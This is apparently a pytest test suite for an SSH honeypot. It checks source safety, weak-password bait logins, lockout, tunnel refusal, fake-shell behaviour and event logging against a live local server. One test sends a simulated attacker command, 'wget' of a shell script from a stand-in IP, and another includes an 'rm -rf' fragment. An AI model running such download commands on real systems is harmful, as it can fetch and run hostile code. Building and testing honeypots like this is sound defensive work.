"""Tests for honeypot/ssh_honeypot.py.

Three layers:
  * static   - read the source code itself: it can never execute anything;
  * unit     - call the pieces directly (login rule, session callbacks, terminal);
  * network  - start a real honeypot on a random local port and attack it with
               a real SSH client, then check what was logged.
"""

import ast
import json
import logging
import socket
import threading
import time
from pathlib import Path

import paramiko
import pytest

from honeypot.event_logger import CORE_FIELDS, EventLogger
from honeypot.fake_shell import FakeShell
from honeypot.ssh_honeypot import (
    ACCEPTED_PASSWORDS,
    MAX_AUTH_TRIES,
    MAX_LINE_BYTES,
    SSH_BANNER,
    Config,
    HoneypotServer,
    HoneypotSession,
    _motd,
    _Terminal,
    load_or_create_host_key,
    password_accepted,
)

SOURCE = Path(__file__).resolve().parents[1] / "honeypot" / "ssh_honeypot.py"
BRAND_WORDS = ("maplepot", "honeypot")


# ---------------------------------------------------------------- fixtures

@pytest.fixture(autouse=True)
def quiet_paramiko():
    """Bad clients make paramiko print tracebacks; they are expected here."""
    logger = logging.getLogger("paramiko")
    old = logger.level
    logger.setLevel(logging.CRITICAL)
    yield
    logger.setLevel(old)


@pytest.fixture(scope="module")
def host_key():
    return paramiko.RSAKey.generate(2048)  # generated once, shared by all tests


@pytest.fixture
def log_path(tmp_path):
    return tmp_path / "events.jsonl"


@pytest.fixture
def session(log_path):
    return HoneypotSession(EventLogger(log_path), "203.0.113.50", 50000, 22)


def make_server(log_path, host_key, **overrides):
    config = Config(port=0, log_path=str(log_path), **overrides)
    server = HoneypotServer(config, EventLogger(log_path), host_key)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


@pytest.fixture
def honeypot(log_path, host_key):
    server = make_server(log_path, host_key)
    yield server
    server.stop()


def read_events(log_path):
    if not log_path.exists():
        return []
    return [json.loads(line) for line in log_path.read_text().splitlines()]


def wait_for_event(log_path, event_type, timeout=8.0, **match):
    """Server threads log asynchronously, so poll until the event appears."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        for event in read_events(log_path):
            if event["event_type"] == event_type and all(event.get(k) == v for k, v in match.items()):
                return event
        time.sleep(0.05)
    raise AssertionError(f"no {event_type} {match} in {read_events(log_path)}")


def ssh_connect(port, password, username="root"):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect("127.0.0.1", port, username=username, password=password,
                   look_for_keys=False, allow_agent=False,
                   timeout=5, banner_timeout=5, auth_timeout=5)
    return client


def read_until(chan, marker: bytes, timeout=5.0) -> bytes:
    data = b""
    deadline = time.monotonic() + timeout
    while marker not in data and time.monotonic() < deadline:
        if chan.recv_ready():
            data += chan.recv(65535)
        else:
            time.sleep(0.02)
    return data


class FakeChannel:
    """Stands in for a paramiko channel: just records what was sent."""

    def __init__(self):
        self.sent = b""

    def sendall(self, data):
        self.sent += data


# ------------------------------------------------------------ static safety

ALLOWED_IMPORTS = {
    "logging", "os", "socket", "threading", "time", "dataclasses",
    "datetime", "pathlib", "paramiko",
    "honeypot.event_logger", "honeypot.fake_shell",
}
BANNED_CALLS = {"system", "popen", "spawn", "eval", "exec", "compile",
                "__import__", "Popen", "run", "call", "check_output", "execv"}


def test_imports_only_allowed_modules():
    tree = ast.parse(SOURCE.read_text(encoding="utf-8"))
    imported = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            imported.update(alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            imported.add(node.module)
    assert imported <= ALLOWED_IMPORTS, imported - ALLOWED_IMPORTS


def test_never_calls_anything_that_executes():
    tree = ast.parse(SOURCE.read_text(encoding="utf-8"))
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            func = node.func
            name = func.attr if isinstance(func, ast.Attribute) else getattr(func, "id", "")
            assert name not in BANNED_CALLS, f"line {node.lineno}: {name}()"


def test_attacker_visible_text_has_no_brand():
    visible = SSH_BANNER + _motd(FakeShell()) + FakeShell().prompt
    for word in BRAND_WORDS:
        assert word not in visible.lower()


def test_banner_matches_stock_ubuntu_openssh():
    assert SSH_BANNER == "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5"


# ------------------------------------------------------------------ config

def test_defaults_are_safe_for_local_runs(monkeypatch):
    for var in ("HONEYPOT_BIND", "HONEYPOT_PORT", "HONEYPOT_ECHO"):
        monkeypatch.delenv(var, raising=False)
    config = Config.from_env()
    assert config.bind == "127.0.0.1"
    assert config.port == 2222
    assert config.echo is False


def test_env_vars_override_defaults(monkeypatch):
    monkeypatch.setenv("HONEYPOT_BIND", "0.0.0.0")
    monkeypatch.setenv("HONEYPOT_PORT", "2022")
    monkeypatch.setenv("HONEYPOT_LOG", "/var/log/x.jsonl")
    monkeypatch.setenv("SENSOR_NAME", "sensor-b")
    monkeypatch.setenv("HONEYPOT_MAX_CONNECTIONS", "5")
    monkeypatch.setenv("HONEYPOT_ECHO", "1")
    config = Config.from_env()
    assert (config.bind, config.port, config.log_path) == ("0.0.0.0", 2022, "/var/log/x.jsonl")
    assert (config.sensor, config.max_connections, config.echo) == ("sensor-b", 5, True)


def test_host_key_is_created_once_then_reused(tmp_path, monkeypatch):
    small = paramiko.RSAKey.generate(1024)  # keep the test fast
    monkeypatch.setattr(paramiko.RSAKey, "generate", staticmethod(lambda bits: small))
    path = tmp_path / "keys" / "host_key"
    first = load_or_create_host_key(str(path))
    assert path.exists()
    second = load_or_create_host_key(str(path))
    assert first.fingerprint == second.fingerprint


# --------------------------------------------------------------- login rule

@pytest.mark.parametrize("password", sorted(ACCEPTED_PASSWORDS))
def test_weak_passwords_are_accepted(password):
    assert password_accepted("root", password)


@pytest.mark.parametrize("password", ["Sup3r-S3cret!", "correct horse battery", "", "ROOT", "admin "])
def test_other_passwords_are_rejected(password):
    assert not password_accepted("root", password)


def test_username_reused_as_password_is_accepted():
    assert password_accepted("oracle", "oracle")
    assert not password_accepted("", "")


# ------------------------------------------------------- session callbacks

def test_successful_login_is_logged(session, log_path):
    assert session.check_auth_password("root", "123456") == paramiko.AUTH_SUCCESSFUL
    assert session.username == "root"
    [event] = read_events(log_path)
    assert event["event_type"] == "auth.success"
    assert (event["username"], event["password"], event["method"], event["attempt"]) == \
        ("root", "123456", "password", 1)
    assert CORE_FIELDS <= event.keys()


def test_failed_logins_count_attempts(session, log_path):
    for _ in range(3):
        assert session.check_auth_password("admin", "nope") == paramiko.AUTH_FAILED
    assert [e["attempt"] for e in read_events(log_path)] == [1, 2, 3]
    assert not session.locked_out


def test_lockout_after_max_failures_stops_logging(session, log_path):
    for _ in range(MAX_AUTH_TRIES + 3):
        session.check_auth_password("root", "nope")
    assert session.locked_out
    assert len(read_events(log_path)) == MAX_AUTH_TRIES
    # once locked out, even a correct password is refused
    assert session.check_auth_password("root", "123456") == paramiko.AUTH_FAILED


def test_login_after_lockout_hangs_up_at_once(session):
    closed = []
    session.transport = type("T", (), {"close": lambda self: closed.append(True)})()
    session.locked_out = True
    assert session.check_auth_password("root", "123456") == paramiko.AUTH_FAILED
    assert session.check_auth_publickey("root", paramiko.RSAKey.generate(1024)) == paramiko.AUTH_FAILED
    assert closed == [True, True]


def test_public_keys_are_refused_but_fingerprinted(session, log_path, host_key):
    assert session.check_auth_publickey("root", host_key) == paramiko.AUTH_FAILED
    [event] = read_events(log_path)
    assert event["method"] == "publickey"
    assert event["key_type"] == "ssh-rsa"
    assert event["fingerprint"] == host_key.fingerprint
    assert event["fingerprint"].startswith("SHA256:")


def test_only_session_channels_are_allowed(session):
    assert session.check_channel_request("session", 0) == paramiko.OPEN_SUCCEEDED
    for kind in ("x11", "forwarded-tcpip", "auth-agent@openssh.com"):
        assert session.check_channel_request(kind, 0) == \
            paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED


def test_tunnel_requests_are_blocked_and_logged(session, log_path):
    result = session.check_channel_direct_tcpip_request(1, ("127.0.0.1", 0), ("10.0.0.7", 3306))
    assert result == paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED
    [event] = read_events(log_path)
    assert (event["event_type"], event["destination"]) == ("tunnel.request", "10.0.0.7:3306")


def test_exec_request_is_recorded(session):
    assert session.check_channel_exec_request(None, b"uname -a")
    assert session.exec_command == "uname -a"
    assert session.ready.is_set()


def test_all_events_share_one_session_id(session, log_path):
    session.check_auth_password("root", "x")
    session.check_auth_password("root", "admin")
    ids = {e["session_id"] for e in read_events(log_path)}
    assert ids == {session.ids["session_id"]}


# ---------------------------------------------------------------- terminal

def feed(term, data):
    return list(term.feed(data))


def test_enter_produces_a_line_and_echoes():
    chan = FakeChannel()
    assert feed(_Terminal(chan, echo=True), b"ls\r") == [("line", "ls")]
    assert chan.sent == b"ls\r\n"


def test_crlf_counts_as_one_enter():
    assert feed(_Terminal(FakeChannel(), echo=True), b"pwd\r\n") == [("line", "pwd")]


def test_backspace_deletes():
    chan = FakeChannel()
    assert feed(_Terminal(chan, echo=True), b"lsx\x7f\r") == [("line", "ls")]
    assert b"\b \b" in chan.sent


def test_arrow_keys_are_ignored():
    assert feed(_Terminal(FakeChannel(), echo=True), b"\x1b[Aid\x1b[D\r") == [("line", "id")]


def test_ctrl_c_clears_the_line():
    events = feed(_Terminal(FakeChannel(), echo=True), b"rm -rf\x03whoami\r")
    assert events == [("interrupt", ""), ("line", "whoami")]


def test_ctrl_d_logs_out_only_on_an_empty_line():
    assert feed(_Terminal(FakeChannel(), echo=True), b"\x04") == [("eof", "")]
    assert feed(_Terminal(FakeChannel(), echo=True), b"ab\x04\r") == [("line", "ab")]


def test_no_echo_without_a_pty():
    chan = FakeChannel()
    assert feed(_Terminal(chan, echo=False), b"id\n") == [("line", "id")]
    assert chan.sent == b""


def test_long_lines_are_capped():
    [(kind, line)] = feed(_Terminal(FakeChannel(), echo=False), b"A" * (MAX_LINE_BYTES * 3) + b"\n")
    assert len(line) == MAX_LINE_BYTES


# ----------------------------------------------------------- network: live

def test_real_client_sees_ubuntu_banner(honeypot):
    client = ssh_connect(honeypot.port, "admin")
    try:
        assert client.get_transport().remote_version == SSH_BANNER
    finally:
        client.close()


def test_wrong_password_is_rejected_and_logged(honeypot, log_path):
    with pytest.raises(paramiko.AuthenticationException):
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect("127.0.0.1", honeypot.port, username="root",
                           password="Sup3r-S3cret!", look_for_keys=False,
                           allow_agent=False, timeout=5)
        finally:
            client.close()
    event = wait_for_event(log_path, "auth.failed")
    assert event["password"] == "Sup3r-S3cret!"
    assert event["src_ip"] == "127.0.0.1"
    wait_for_event(log_path, "client.version")


def test_exec_command_gets_fake_output(honeypot, log_path):
    client = ssh_connect(honeypot.port, "123456")
    try:
        _, stdout, _ = client.exec_command("uname -s; whoami")
        assert stdout.read().decode() == "Linux\nroot\n"
        assert stdout.channel.recv_exit_status() == 0
    finally:
        client.close()
    assert wait_for_event(log_path, "command.input")["mode"] == "exec"
    wait_for_event(log_path, "connection.close", reason="exec complete")


def test_interactive_session_end_to_end(honeypot, log_path):
    client = ssh_connect(honeypot.port, "root")
    try:
        chan = client.invoke_shell()
        welcome = read_until(chan, b"# ").decode()
        assert "Welcome to Ubuntu" in welcome
        chan.send("cd /tmp\r")
        # A pty echoes what is typed and ends lines with \r\n, like real sshd.
        assert read_until(chan, b"/tmp# ").startswith(b"cd /tmp\r\n")
        chan.send("wget http://203.0.113.9/x.sh\r")
        assert b"Connection timed out.\r\n" in read_until(chan, b"/tmp# ")
        chan.send("exit\r")
        assert b"logout" in read_until(chan, b"logout")
    finally:
        client.close()
    download = wait_for_event(log_path, "command.input", command="wget http://203.0.113.9/x.sh")
    assert download["downloads"] == ["http://203.0.113.9/x.sh"]
    assert download["mode"] == "shell"
    wait_for_event(log_path, "connection.close", reason="logout")


def test_nothing_the_attacker_sees_mentions_the_brand(honeypot):
    client = ssh_connect(honeypot.port, "root")
    seen = b""
    try:
        chan = client.invoke_shell()
        seen += read_until(chan, b"# ")
        for cmd in ("hostname", "uname -a", "cat /etc/os-release", "ls -la /", "ps aux"):
            chan.send(cmd + "\r")
            seen += read_until(chan, b"# ")
        seen += client.get_transport().remote_version.encode()
    finally:
        client.close()
    for word in BRAND_WORDS:
        assert word not in seen.decode(errors="replace").lower()


def test_brute_force_is_cut_off_after_six_failures(honeypot, log_path):
    transport = paramiko.Transport(("127.0.0.1", honeypot.port))
    transport.connect()
    try:
        for i in range(MAX_AUTH_TRIES):
            with pytest.raises(paramiko.AuthenticationException):
                transport.auth_password("root", f"wrong{i}")
        # Like OpenSSH, a 7th guess must never get a normal "wrong password"
        # reply: the server has hung up, whether the client is fast or slow.
        # (paramiko's client reports a hang-up as an auth error too, so check
        # whether the connection is still alive rather than the error type.)
        with pytest.raises((paramiko.SSHException, EOFError, OSError)):
            transport.auth_password("root", "one-more-try")
        assert not transport.is_active()
    finally:
        transport.close()
    wait_for_event(log_path, "connection.close", reason="too many auth failures")
    failures = [e for e in read_events(log_path) if e["event_type"] == "auth.failed"]
    assert len(failures) == MAX_AUTH_TRIES


def test_tunnel_through_live_server_is_refused(honeypot, log_path):
    client = ssh_connect(honeypot.port, "admin")
    try:
        with pytest.raises(paramiko.ChannelException):
            client.get_transport().open_channel(
                "direct-tcpip", ("10.0.0.7", 3306), ("127.0.0.1", 0), timeout=5)
    finally:
        client.close()
    assert wait_for_event(log_path, "tunnel.request")["destination"] == "10.0.0.7:3306"


def test_non_ssh_traffic_is_dropped_and_logged(honeypot, log_path):
    with socket.create_connection(("127.0.0.1", honeypot.port), timeout=5) as sock:
        assert sock.recv(100).startswith(b"SSH-2.0-OpenSSH")
        sock.sendall(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
    wait_for_event(log_path, "connection.close", reason="handshake failed")


def test_connections_over_the_limit_are_dropped(log_path, host_key):
    server = make_server(log_path, host_key, max_connections=1)
    try:
        with socket.create_connection(("127.0.0.1", server.port), timeout=5) as first:
            assert first.recv(100).startswith(b"SSH-2.0")      # holds the only slot
            with socket.create_connection(("127.0.0.1", server.port), timeout=5) as second:
                assert second.recv(100) == b""                 # closed straight away
    finally:
        server.stop()


def test_every_connection_logs_open_and_close(honeypot, log_path):
    client = ssh_connect(honeypot.port, "admin")
    client.close()
    closed = wait_for_event(log_path, "connection.close")
    opened = wait_for_event(log_path, "connection.open")
    assert opened["session_id"] == closed["session_id"]
    assert closed["duration_s"] >= 0
    for event in read_events(log_path):
        assert CORE_FIELDS <= event.keys()
        assert event["dst_port"] == honeypot.port
